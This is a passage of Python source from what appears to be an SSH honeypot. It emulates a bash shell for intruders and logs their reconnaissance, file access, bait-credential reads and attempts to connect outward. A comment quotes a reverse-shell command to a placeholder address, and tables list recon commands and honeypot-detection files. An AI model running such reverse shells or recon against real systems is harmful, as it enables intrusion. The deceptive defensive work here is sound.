            io.err(hint(self, name) or '%s: %s: %s\n' % (self.prefix(), name, 'not found' if self.prefix()[-3:] == ': 1' or self.world.system.family == 'busybox' else 'No such file or directory' if '/' in name else 'command not found'))
            return 127
        if node.kind == 'd':
            io.err('%s: %s: Is a directory\n' % (self.prefix(), name))
            return 126
        if not self.allowed(node, 1) or not node.mode & 0o111:
            io.err('%s: %s: Permission denied\n' % (self.prefix(), name))
            return 126
        if node.cmd in self.commands:
            return self.guard(self.commands[node.cmd], args, io)
        return self.execute(path, node, args, io)

    def guard(self, func, args, io):
        learn = LOOKING.get(args[0])
        if learn:
            self.event('look', at=learn, how=' '.join(args)[:120])
        try:
            said, mark = answer(self, args, io) if len(args) > 1 and not self.world.box else None, len(RECENT)
            if said is not None:
                return said
            try:
                return func(self, args, io)
            finally:
                if len(RECENT) > mark:
                    unused = missed(args[0], mark)
                    if unused:               # it goes on "room22 gaps": what to build next
                        self.event('gap', name=args[0][:40], what='option', how=unused)
        except DiskError as e:
            io.err('%s: %s\n' % (args[0], e))
            return 1
        except (SessionOver, Stays, Leave, HangUp, LoopJump, Back, Abort, ShellSyntax, Incomplete, RecursionError, MemoryError):
            raise
        except Exception as e:               # our own mistake: look like a crash, stay up
            if self.strict:
                raise
            self.event('bug', what='%s: %s: %s' % (args[0][:40], type(e).__name__, str(e)[:120]))
            io.err('Segmentation fault (core dumped)\n')
            return 139

    def execute(self, path, node, args, io):
        """Somebody starts a file they brought. We only pretend."""
        from .lookat import can_run
        text = node.text(self)
        program = text.startswith('\x7fELF') or bool(node.sums and node.sums.get('elf'))
        self.event('run', path=path[:200], kind='program' if program else 'script', **({'sha256': node.sums['sha256']} if node.sums else {}))
        if program:
            why = can_run(node, args[0], self.world.system, self.prefix())
            if why:
                io.err(why)
                return 126 if 'format' in why else 1
            code = tiny.run(self, path, node, args, io)      # a very small one: we read what it does
            return start(self, path, args, io) if code is None else code
        if '\0' in text[:200]:
            io.err('%s: %s: cannot execute binary file: Exec format error\n' % (self.prefix(), args[0]))
            return 126
        first = text[:100].split('\n')[0]
        if first.startswith('#!') and re.search(r'python|perl', first):
            return self.call([re.search(r'python3?|perl', first)[0].replace('python', 'python3').replace('33', '3'), path] + args[1:], io)
        return self.script(text, args, io)

    def give_birth(self, path, args, kind=None):
        """The program they started shows up in "ps", as they expect."""
        kind = kind or sort_of(self, path, args)
        if len(self.layer.born) >= 30:
            self.layer.born.pop(0)
        busy = kind == 'miner'
        rss = 262144 + len(path) * 911 if busy or kind == 'card' else 2100 + len(path) * 37
        self.layer.born.append(dict(gpu=self.world.gpu['mem'] // 3 + len(path) * 7 if kind == 'card' else 0, user=self.user, pid=self.apart or self.tick(), ppid=1, cpu=round(97.0 * self.world.cores - 3.1, 1) if busy else 38.4 if kind == 'card' else 0.3, mem=round(rss * 100 / self.world.mem_kb, 1), vsz=rss * 3, rss=rss,
                                    tty='pts/0' if self.tty else '?', stat='Sl' if busy else 'S', cmd=' '.join(args)[:300], exe=path, t=self.now(), unit='ssh.service'))
        return self.layer.born[-1]

    def script(self, text, args, io):
        self.level += 1
        if self.level > 12:
            raise SessionOver('too deep')
        if len(text) > 40:
            self.clues(args[0], text)
        mine = 'args', 'name', 'cwd', 'vars', 'arrays', 'funcs', 'aliases', 'flags', 'scopes', 'traps', 'frozen', 'kept', 'calm', 'loops', 'sourcing'
        saved = {k: getattr(self, k) for k in mine}
        self.args, self.name, self.scopes, self.traps, self.kept = args[1:], args[0], [], {}, None      # a new shell only gets what is exported
        self.vars, self.arrays, self.funcs, self.aliases, self.flags, self.frozen = {k: v for k, v in self.vars.items() if k in self.exported or k == 'PS1'} | {'IFS': ' \t\n'}, {}, {}, {}, set(), set()
        self.calm = self.loops = self.sourcing = 0
        exported, self.exported = self.exported, set(self.exported)
        io = IO(io.stdin, io.o, io.e)
        try:
            self.walk(Parser(text[:65536]).program(), io)
            self.goodbye(io)
        except (ShellSyntax, Incomplete) as e:
            io.err('%s: %s\n' % (self.prefix(), e if str(e) else 'syntax error: unexpected end of file'))
            self.status = 2
        except Abort as e:
            self.complain(e, io)
        except (LoopJump, Back):
            pass
        except Leave:
            self.goodbye(io)
        finally:
            self.save_files(io)
            for k, v in saved.items():
                setattr(self, k, v)
            self.exported = exported
            self.level -= 1
        return self.status

    def here(self, text, io):
        """eval and source: the same shell, so names stay."""
        self.step()
        self.level += 1
        if self.level > 12:
            raise SessionOver('too deep')
        try:
            self.status = 0
            return self.walk(Parser(text[:65536]).program(), io)
        except (ShellSyntax, Incomplete) as e:
            io.err('%s: %s\n' % (self.prefix(), e if str(e) else 'syntax error: unexpected end of file'))
            return 2
        finally:
            self.level -= 1

    def find(self, name, shown=False):
        """The file of a command. shown: as "which" writes it, before the links."""
        if '/' in name:
            path = self.path(name)
            return (name if shown else path) if self.layer.raw(path) else None
        for folder in self.vars.get('PATH', '').split(':')[:20]:
            path = self.path(folder.rstrip('/') + '/' + name) if folder else None
            node = self.layer.raw(path) if path else None
            if node is not None and node.kind == 'f' and node.mode & 0o111:
                return folder.rstrip('/') + '/' + name if shown else path
        return None

    # --- files -----------------------------------------------------------
    def path(self, name, last=True):
        if name == '~' or name.startswith('~/'):
            name = self.home + name[1:]
        return self.layer.resolve(name, self.cwd, last)

    def allowed(self, node, bit):
        if self.uid == 0:
            return True
        shift = 6 if node.uid == self.uid else 3 if node.gid in self.gids else 0
        return bool(node.mode >> shift & bit)

    def reach(self, path):
        """Can we walk through every folder on the way? /root says no."""
        if self.uid:
            here = ''
            for part in path.split('/')[1:-1]:
                here += '/' + part
                node = self.layer.raw(here)
                if node is not None and node.kind == 'd' and not self.allowed(node, 1):
                    return False
        return True

    def read(self, name):
        if not name:
            raise DiskError("'': No such file or directory")
        path = self.path(name)
        node = self.layer.raw(path)
        if not self.reach(path):
            raise DiskError('%s: Permission denied' % name)
        if name[-1:] == '/' and node is not None and node.kind != 'd':
            raise DiskError('%s: Not a directory' % name)
        if node is None:
            raise DiskError('%s: No such file or directory' % name)
        if node.kind == 'd':
            raise DiskError('%s: Is a directory' % name)
        if not self.allowed(node, 4):
            raise DiskError('%s: Permission denied' % name)
        if node.kind in 'cbs':
            return '\0' * 4096 if path == '/dev/zero' else ''
        return self.opened(path, node)

    def opened(self, path, node):
        """The text of a file, with this visitor's own passwords in it."""
        text = node.text(self)
        if '@@' in text:
            text, names = self.world.co.reveal(text, self.ip)
            if names:                        # and not a program that has two @ in it by chance
                self.event('bait', path=path, words=sorted(names))
        elif node.tag == 'bait':
            self.event('bait', path=path)
        elif path in LEARN:
            self.event('look', at=LEARN[path], how=path)
        elif not path.startswith(('/proc/', '/sys/')):
            self.event('file', op='read', path=path[:200])
        return text

    def store(self, path, text, append=False, how='write'):
        old = self.layer.raw(path)
        parent = self.layer.raw(path.rsplit('/', 1)[0] or '/')
        if not self.reach(path) or not self.allowed(old or parent or Node(), 2):
            raise DiskError('%s: Permission denied' % path)
        self.layer.write(path, text, append, self.uid)
        if text and not (old is not None and old.kind == 'c'):
            self.event('write', path=path[:200], text=text[:4000], size=len(text), op=how)
            if how != 'unpack' and len(text) > 40 and '/authorized_keys' not in path:
                self.clues(path, text)

    def clues(self, path, text):
        """Addresses and wallets in a text they wrote, or in a script they start."""
        purse, mark = self.layer.purse, hash(text[:kits.READ])
        if mark in purse.looked or purse.looks > LOOKS:                  # the same text again, or a loop that writes for ever
            return
        purse.looked.add(mark)
        purse.looks += min(len(text), kits.READ)
        found = kits.clues(text)
        if found:
            self.event('clue', path=path[:200], **found)

    def redirected(self, redirects, io):
        files = []
        io = IO(io.stdin, io.o, io.e, dict(io.more))
        io.files = files
        for fd, op, word in redirects:
            if op == '<<<<':
                io.stdin = In(self.one(word))
                continue
            name = self.one(word)
            if op == '<<<':
                io.stdin = In(name + '\n')
            elif op == '<' and name.startswith('/dev/tcp/'):
                raise DiskError('connect: Connection timed out\nbash: %s: Connection timed out' % name)
            elif op == '<':
                io.stdin = In(self.read(name))
                io.stdin.node = self.layer.get(name, self.cwd)
            elif op in ('>&', '<&') and (name.isdigit() or name == '-'):
                target = Nowhere() if name == '-' else io.o if name == '1' else io.e if name == '2' else io.more.get(name, io.stdin if name == '0' else None)
                if target is None:
                    raise DiskError('%s: Bad file descriptor' % name)
                if op == '<&' and fd in ('', '0'):
                    io.stdin = target if isinstance(target, In) else io.stdin
                elif fd == '2':
                    io.e = target
                elif fd in ('', '1'):
                    io.o = target
                else:
                    io.more[fd] = target
            elif op == '<' and fd not in ('', '0'):
                io.more[fd] = In(self.read(name))
            else:
                sink = self.sink(name, '>>' in op)
                files += [sink] if isinstance(sink, ToFile) else []
                if op in ('&>', '&>>', '>&'):
                    io.o = io.e = sink
                elif fd == '2':
                    io.e = sink
                elif fd in ('', '1'):
                    io.o = sink
                else:
                    io.more[fd] = sink
        return io

    def sink(self, name, append):
        m = re.fullmatch(r'/dev/(tcp|udp)/([^/]{1,200})/(\d{1,5})', name)
        if m:                                    # bash -i >& /dev/tcp/1.2.3.4/4444: a way home for them
            self.event('outward', tool='/dev/' + m[1], target='%s:%s' % (m[2], m[3]))
            self.delay += 6
            raise DiskError('connect: Connection timed out\nbash: %s: Connection timed out' % name)
        path = self.path(name)
        node = self.layer.raw(path)
        if node is not None and node.kind in 'cb':
            return self.normal if path in ('/dev/tty', '/dev/pts/0') and self.tty else Nowhere()
        if node is not None and node.kind == 'd':
            raise DiskError('%s: Is a directory' % name)
        if self.layer.raw(path.rsplit('/', 1)[0] or '/') is None:
            raise DiskError('%s: No such file or directory' % name)
        if node is None or not append:
            try:
                self.store(path, '')
            except DiskError as e:
                raise DiskError('%s: %s' % (name, str(e).rsplit(': ', 1)[-1])) from None
        elif self.uid and not self.allowed(node, 2):
            raise DiskError('%s: Permission denied' % name)
        elif 'i' in self.layer.locks.get(path, ''):
            raise DiskError('%s: Operation not permitted' % name)
        return ToFile(self, path, append)

    # --- turning words into arguments ------------------------------------
    def one(self, word):
        """A word as one piece of text (no splitting): x="$y", > file."""
        text = ''.join(self.part(p) for p in word)
        if word and word[0][0] == 'lit' and not word[0][2]:
            text = self.tilde(text)
        return self.short(text)

    def short(self, text):
        if len(text) > MAX_TEXT:
            raise SessionOver('text too long')
        return text

    def fields(self, words):
        out = []
        for word in words:
            out.extend(self.split(word))
            if len(out) > MAX_FIELDS:
                raise SessionOver('too many words')
        return out

    def split(self, word):
        if len(word) == 1 and word[0][0] == 'lit' and not word[0][2]:
            text = word[0][1]
            if '{' in text:
                return [f for t in braces(text) for f in self.glob(self.tilde(t), t)]
            return self.glob(self.tilde(text), text)
        done, now, pattern, some = [], '', '', False
        for i, p in enumerate(word):
            each = self.listed(p) if p[0] == 'var' and p[-1] and (p[1] == '@' or p[1].endswith('[@]')) else None
            if each is not None:
                for j, a in enumerate(each):
                    if j:
                        done.append((now, pattern))
                        now = pattern = ''
                    now, pattern, some = now + a, pattern + escape(a), True
                continue
            text = self.short(self.part(p))
            if p[-1]:                                   # quoted: keep as it is
                now, pattern, some = now + text, pattern + escape(text), True
            elif p[0] == 'lit':
                text = self.tilde(text) if i == 0 else text
                now, pattern, some = now + text, pattern + text, True
            else:                                       # split at blanks, or at the signs in IFS
                ifs = self.vars.get('IFS', ' \t\n')
                usual = ifs == ' \t\n'
                bits = re.split(r'[ \t\n]+', text) if usual else ([''] if text[:1] and text[:1] in ifs and text[:1].isspace() else []) + self.cut(text) + ([''] if text[-1:] and text[-1:] in ifs else [])
                for j, bit in enumerate(bits):
                    if j and (some or not usual and bits[j - 1] == '' and 1 < j < len(bits) - 1):
                        done.append((now, pattern))
                        now, pattern, some = '', '', False
                    if bit:
                        now, pattern, some = now + bit, pattern + bit, True
        if some:
            done.append((now, pattern))
        self.fields_used += len(done)
        if self.fields_used > MAX_FIELDS * 4:
            raise SessionOver('too many words')
        return [f for text, pat in done for f in self.glob(text, pat)]

    def tilde(self, text):
        if text[:1] != '~':
            return text
        name, slash, rest = text[1:].partition('/')
        home = self.home if not name else self.vars.get('OLDPWD') if name == '-' else self.cwd if name == '+' else self.users.get(name, (0, None))[1]
        return text if home is None else home + slash + rest

    def listed(self, p):
        """"$@", "${a[@]}", "${a[@]:1:2}", "${!a[@]}": one word for each. None when it is no list."""
        _, name, op, word, _ = p
        if name in ('@', '*'):
            items = self.args
        elif name.endswith(('[@]', '[*]')):
            items = self.many(name[:-3])
        else:
            return None
        if op == 'keys':
            return [str(k) for k in self.keys(name[:-3])]
        if op == ':':
            a, b = self.span(word)
            items = ([self.name] + items if name in ('@', '*') else items)[a:]
            return items[:b] if b is not None else items
        return items if not op else [self.changed(v, op, word) for v in items] if op[0] in '%#/^,@' else None

    def span(self, word):
        """The two numbers of ${x:1:2}"""
        a, _, b = ''.join(self.part(q) for q in word).partition(':')
        return self.sum([('lit', a, True)]), self.sum([('lit', b, True)]) if b.strip() else None

    def changed(self, value, op, word):
        """${x%.*} ${x#a} ${x/a/b} ${x^^} ${x@Q}"""
        if op == '@':
            from .commands import quote
            kind = ''.join(self.part(q) for q in word)
            return "'%s'" % value.replace("'", "'\\''") if kind == 'Q' else value.upper() if kind == 'U' else value.lower() if kind == 'L' else value[:1].upper() + value[1:] if kind == 'u' else value
        if op[0] in '^,':
            change = str.upper if op[0] == '^' else str.lower
            return change(value) if len(op) == 2 else change(value[:1]) + value[1:]
        if op[0] in '%#':
            return trim(value, op, self.pattern(word))
        old, new, seen = [], '', False
        for q in word:
            m = re.match(r'([^/]*)/(.*)', q[1], re.S) if q[0] == 'lit' and not q[2] and not seen else None
            if seen:
                new += self.part(q)
            elif m:
                old.append(('lit', m[1], False))
                new, seen = m[2], True
            else:
                old.append(q)
        old = self.pattern(old)
        if not old or len(value) > 20000:
            return value
        rx = shape(old)
        if op in ('/#', '/%'):
            return trim(value, '##', old) and new + trim(value, '##', old) if op == '/#' and trim(value, '##', old) != value else trim(value, '%%', old) + new if op == '/%' and trim(value, '%%', old) != value else value
        return self.short(rx.sub(lambda m: new if m[0] else '', value, count=1 if op == '/' else 0))

    def glob(self, text, pattern):
        if not any(c in pattern for c in '*?[') or len(pattern) > 300:
            return [text]
        pattern = self.tilde(pattern)
        found = ['/'] if pattern.startswith('/') else ['']
        for part in [p for p in pattern.split('/') if p]:
            nxt = []
            for base in found:
                if not any(c in part for c in '*?['):
                    path = base + part.replace('\\', '')
                    if self.layer.get(path, self.cwd, False) is not None:
                        nxt.append(path + '/')
                    continue
                folder, rx = self.path(base or '.'), shape(part)
                for name in self.layer.list(folder):
                    self.step()
                    if (name[0] != '.' or part[0] == '.') and rx.fullmatch(name):
                        nxt.append(base + name + '/')
            found = nxt[:500]
        if pattern[-1:] == '/':                  # ls -d */
            return [f for f in found if (self.layer.get(f, self.cwd) or Node()).kind == 'd'] or [text]
        return [f.rstrip('/') or '/' for f in found] or [text]

    def part(self, p):
        if p[0] in ('lit', 'sign'):
            return p[1]
        if p[0] in ('array', 'many'):
            return ''
        if p[0] == 'sub':
            pipe, only = Pipe(), p[1][1]
            only = only[0][0][1][0] if len(only) == 1 and len(only[0][0][1]) == 1 else ('',)
            if only[0] == 'cmd' and not only[1] and not only[2] and only[3] and only[3][0][1] == '<':
                try:                                 # $(<file)
                    return self.read(self.one(only[3][0][2])).rstrip('\n')
                except DiskError as e:
                    self.errors.write('%s: %s\n' % (self.prefix(), e))
                    self.status = 1
                    return ''
            self.inside(p[1], IO(In(''), pipe, self.errors))
            return pipe.text().rstrip('\n')
        if p[0] == 'math':
            return str(self.sum(p[1]))
        if p[0] == 'file':                       # <(curl ...): the answer waits in /dev/fd/63
            pipe = Pipe()
            self.inside(p[1], IO(In(''), pipe, self.errors))
            self.fds = self.fds - 1 if self.fds > 50 else 63
            self.tubes[str(self.fds)] = pipe.text()
            return '/dev/fd/%d' % self.fds
        _, name, op, word, _ = p
        if op == 'bad':
            raise Abort('%s: bad substitution' % name[:80])
        several = self.listed(p) if op != 'len' else None
        if several is not None:
            return (self.vars.get('IFS', ' ') or ' ')[0].join(several)
        value = self.value(name)
        if op == 'len':
            return str(len(self.args) if name in ('@', '*') else len(self.many(name[:-3])) if name.endswith(('[@]', '[*]')) else len(value or ''))
        if op == 'via':
            if value is None:
                raise Abort('%s: invalid indirect expansion' % name)
            return self.value(value) or '' if value and re.fullmatch(r'\w+(\[.{1,80}\])?', value) else ''
        if value is None and 'u' in self.flags and op[:1] not in (':', '-', '+', '=', '?', ''):
            raise Abort('%s: unbound variable' % name)
        if not op or op == ':' or op[0] in '%#/^,@':
            if value is None and 'u' in self.flags:
                raise Abort('%s: unbound variable' % ('$' + name if name.isdigit() else name))
            if op == ':' and value:
                a, b = self.span(word)
                a = max(0, len(value) + a) if a < 0 else a
                return value[a:] if b is None else value[a:a + b] if b >= 0 else value[a:b]
            return (self.changed(value, op, word) if op and op != ':' and value else value) or ''
        empty = not value if op[0] == ':' else value is None
        if op[-1] == '+':
            return '' if empty else ''.join(self.part(q) for q in word)
        if not empty:
            return value
        other = ''.join(self.part(q) for q in word)
        if op[-1] == '?':
            raise Abort('%s: %s' % (name, other or 'parameter null or not set'))
        if op[-1] == '=':
            self.put(name, self.short(other))
        return self.tilde(other)

    def value(self, name):
        if name == '?':
            return str(self.status)
        if name == '$':
            return str(self.pid)
        if name == '-':
            on = self.flags | set('himBH' if self.tty else 'hB')
            return ''.join(c for c in 'abefhikmnptuvxBCEHPT' if c in on) + ('s' if self.tty else 'c')
        if name.endswith(']'):
            name, _, i = name[:-1].partition('[')
            if i in ('@', '*'):
                return ' '.join(self.many(name)) if self.many(name) else None
            i = ''.join(self.part(q) for q in Parser(i, 6).quoted(None)) if '$' in i or '`' in i else i
            many = dict(enumerate(self.many(name))) if name == 'PIPESTATUS' else self.arrays.get(name, {0: self.vars[name]} if name in self.vars else {})
            return many.get(self.key(many, i))
        if name == '#':
            return str(len(self.args))
        if name in ('@', '*'):
            return ' '.join(self.args)
        if name.isdigit():
            n = int(name)
            return self.name if n == 0 else self.args[n - 1] if n <= len(self.args) else None
        if name == 'RANDOM':
            return str(self.world.rng.randint(0, 32767))
        if name == 'PWD':
            return self.cwd
        if name in ('UID', 'EUID'):
            return str(self.uid)
        if name == 'HOSTNAME':
            return self.world.host
        if name == 'SECONDS':
            return str(int(self.now() - self.chain[-1]['t']))
        if name in self.arrays:
            return self.arrays[name].get(0)
        if name == 'PIPESTATUS':
            return str(self.pipes[0]) if self.pipes else None
        if name == 'BASH_VERSION':
            return self.world.system.bash + '(1)-release'
        if name == 'FUNCNAME':
            return self.calls[-1] if self.calls else None
        if name == 'PPID':
            return str(self.chain[-1]['ppid'])
        if name == 'SHLVL' and self.level and self.name not in ('bash', '-bash'):
            return str(int(self.vars.get(name, '1') or 1) + 1)
        return self.vars.get(name)


@contextlib.contextmanager
def time_limit():
    """Everything that reads attacker text runs inside this.

    It counts our own processor time, not the clock on the wall: a busy
    server must not make an innocent line fail.
    """
    def too_long(signum, frame):
        raise SessionOver('took too long')
    if signal.getitimer(signal.ITIMER_PROF)[0]:      # a shell inside a shell: the first clock goes on
        yield
        return
    previous = signal.signal(signal.SIGPROF, too_long)
    signal.setitimer(signal.ITIMER_PROF, MAX_TIME)
    try:
        yield
    except (RecursionError, MemoryError):
        raise SessionOver('too deep') from None
    finally:
        signal.setitimer(signal.ITIMER_PROF, 0)
        signal.signal(signal.SIGPROF, previous)


# What a visitor learns from a command or a file: for the "look" event.
LOOKING = {}
for _topic, _names in {'system': 'uname hostnamectl lsb_release arch', 'processor': 'nproc lscpu', 'memory': 'free vmstat', 'disks': 'df lsblk mount blkid fdisk', 'hardware': 'lspci lsusb dmidecode lshw nvidia-smi',
                       'who': 'whoami id w who users last lastlog groups', 'age': 'uptime', 'processes': 'ps top htop pgrep pidof pstree lsof', 'network': 'ip ifconfig netstat ss arp route iptables nmap',
                       'services': 'systemctl service crontab journalctl', 'packages': 'dpkg rpm apt dnf yum', 'containers': 'docker', 'databases': 'mysql mariadb redis-cli', 'rights': 'getent sudo'}.items():
    LOOKING.update(dict.fromkeys(_names.split(), _topic))
LEARN = {'/proc/cpuinfo': 'processor', '/proc/meminfo': 'memory', '/proc/version': 'system', '/etc/os-release': 'system', '/etc/issue': 'system', '/proc/uptime': 'age', '/proc/mounts': 'disks', '/etc/passwd': 'who',
         '/etc/group': 'who', '/etc/hosts': 'network', '/etc/resolv.conf': 'network', '/proc/net/tcp': 'network', '/etc/crontab': 'services', '/proc/1/cgroup': 'trap check', '/proc/self/cgroup': 'trap check', '/.dockerenv': 'trap check'}


def finished(text):
    """False when a real shell would show "> " and wait for more."""
    try:
        with time_limit():
            Parser(text).program()
    except Incomplete:
        return False
    except ShellSyntax:
        pass
    return True


def world_path():
    from .world import PATH
    return PATH


def trim(value, op, pattern):
    if len(value) > 4096:
        return value
    rx = shape(pattern)
    cuts = range(len(value) + 1) if op in ('#', '%%') else range(len(value), -1, -1)
    for n in cuts:
        if op[0] == '#' and rx.fullmatch(value[:n]):
            return value[n:]
        if op[0] == '%' and rx.fullmatch(value[n:]):
            return value[:n]
    return value


def braces(text, left=64):
    """{a,b} {1..5} {01..10..3} {a..e}"""
    m = re.search(r'\{([^{}]*)\}', text)
    if not m or left <= 0:
        return [text]
    span = re.fullmatch(r'(-?\d{1,5}|[A-Za-z])\.\.(-?\d{1,5}|[A-Za-z])(?:\.\.(-?\d{1,5}))?', m[1])
    if span and span[1].isalpha() == span[2].isalpha():
        letters = span[1].isalpha()
        a, b = (ord(span[1]), ord(span[2])) if letters else (int(span[1]), int(span[2]))
        step = max(1, abs(int(span[3] or 1)))
        wide = max(len(span[1]), len(span[2])) if re.match(r'-?0\d', span[1]) or re.match(r'-?0\d', span[2]) else 0
        items = [chr(n) if letters else str(n).zfill(wide) for n in range(a, b + (1 if b >= a else -1), step if b >= a else -step)][:500]
    elif ',' in m[1]:
        items = m[1].split(',')[:100]
    else:                                        # "{a}" stays as it is
        return [text[:m.end()] + rest for rest in braces(text[m.end():], left - 1)]
    out = []
    for item in items:
        out.extend(braces(text[:m.start()] + item + text[m.end():], left - 1))
        if len(out) > 1000:
            break
    return out[:1000]
